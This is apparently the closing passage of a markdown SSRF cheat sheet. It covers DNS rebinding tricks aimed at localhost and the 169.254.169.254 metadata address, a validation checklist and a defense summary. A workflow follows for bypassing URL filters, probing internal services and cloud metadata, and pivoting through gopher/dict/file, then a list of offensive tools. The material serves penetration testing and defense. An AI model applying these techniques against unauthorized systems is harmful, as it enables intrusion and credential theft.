```

- `rbndr.us` alternates between two hex-encoded IPv4 addresses (`7f000001` = `127.0.0.1`, `a9fea9fe` = `169.254.169.254`).
- `1u.ms` supports `make-<IP1>-rebind-<IP2>-rr.1u.ms`; check the current syntax and timeout options before relying on it.
- Public rebinding domains can disappear or be blocked; self-host controlled DNS or use [Singularity](https://github.com/nccgroup/singularity) when you need a reliable setup.
- `nip.io`, `sslip.io`, and `xip.io` are static hostname-to-IP mappings, not rebinding.
- Low TTL is not always enough: resolvers, browsers, and HTTP clients may cache or pin the first answer.
- Multiple A records are another path: one public IP and one internal IP in the same response, then let client failover reach the internal address.
- The target usually receives the original `Host` header. Virtual-host routing, TLS SNI, and certificate validation can break the request; plain HTTP and services that ignore `Host` are easiest.
- Browsers may block public-to-private requests with Private Network Access (PNA), so test the target browser and scheme.

Checklist:

```text
1. Does the app resolve once and connect to that IP, or resolve again?
2. Is validation done before redirects? Re-check the final host/IP after every redirect.
3. Are multiple A records, IPv6 AAAA, and low TTL respected?
4. Does the HTTP client support DNS pinning or a custom resolver?
5. Does the internal service require a specific Host header or TLS certificate?
```

Defense: resolve once, validate every returned address, connect only to the validated IP, keep the original hostname for `Host`/SNI/certificate checks, re-check on redirects and retries, and enforce egress firewall rules.

## Workflow

1. Find the server-side fetch sink: obvious URL parameters, JSON/XML fields, webhook/callback settings, import/export features, previews, renderers, proxy routes, and analytics/link-scanner headers.
2. Determine how much of the URL you control: scheme, host, port, path, query, fragment, method, body, headers, and partial URLs assembled server-side. Note whether the response body is reflected, error-only, timing-only, or completely blind.
3. Map validation and decoding: allowlist vs denylist, single/double decode order, parser used by the validator vs the HTTP client, redirect following, DNS resolution/pinning, and blocked schemes/ports.
4. Test bypasses in order: [Localhost Bypass](#localhost-bypass), [Hostname Bypass](#hostname-bypass), [Allowlist Bypass](#allowlist-bypass), [Parser Confusion](#parser-confusion), [Redirect Bypass](#redirect-bypass), then [DNS Rebinding](#dns-rebinding) or [Proxy Misconfigurations](#proxy-misconfigurations).
5. Probe localhost and internal networks: common admin ports, Docker/Compose service names, and cloud metadata. For metadata, match provider headers and method; see [Cloud Metadata](#cloud-metadata) and [Cloud / Metadata](../cloud/metadata.md).
6. Escalate with protocol pivots when `gopher://`, `dict://`, `file://`, or Java wrappers are supported: Redis, Memcached, FastCGI/PHP-FPM, SMTP, MySQL/PostgreSQL, Zabbix, Java RMI, uWSGI, Tomcat, and Docker API.
7. For blind SSRF, use unique DNS/HTTP callbacks plus timing, error, and renderer-resource tricks; do not stop at a DNS-only callback. Check headers such as `Referer` and HTML-to-PDF/PDF-library fetches.
8. Confirm impact with a harmless read or callback before destructive actions (container creation, queue jobs, webshell writes), and keep the exact payload chain for the report.

## References

- [PortSwigger: SSRF](https://portswigger.net/web-security/ssrf)
- [PortSwigger: Blind SSRF](https://portswigger.net/web-security/ssrf/blind)
- [PortSwigger: URL validation bypass cheat sheet](https://portswigger.net/web-security/ssrf/url-validation-bypass-cheat-sheet)
- [OWASP: Server-Side Request Forgery Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Server_Side_Request_Forgery_Prevention_Cheat_Sheet.html)
- [HackTricks: SSRF](https://hacktricks.wiki/en/pentesting-web/ssrf-server-side-request-forgery/index.html)
- [PayloadsAllTheThings: SSRF](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Server%20Side%20Request%20Forgery)
- [PayloadsAllTheThings: SSRF Advanced Exploitation](https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Server%20Side%20Request%20Forgery/SSRF-Advanced-Exploitation.md)
- [Gopherus](https://github.com/tarunkant/Gopherus)
- [SSRFmap](https://github.com/swisskyrepo/SSRFmap)
- [remote-method-guesser](https://github.com/qtc-de/remote-method-guesser)
- [SSRF Proxy](https://github.com/bcoles/ssrf_proxy)
- [Interactsh](https://github.com/projectdiscovery/interactsh)
- [r3dir](https://github.com/Horlad/r3dir)
- [assetnote/blind-ssrf-chains](https://github.com/assetnote/blind-ssrf-chains)
- [nccgroup/Singularity](https://github.com/nccgroup/singularity)
- [HTTP2-CONNECT-Tunnel](https://github.com/fl0mb/HTTP2-CONNECT-Tunnel)
- [HighOnCoffee: SSRF Cheat Sheet](https://highon.coffee/blog/ssrf-cheat-sheet/)
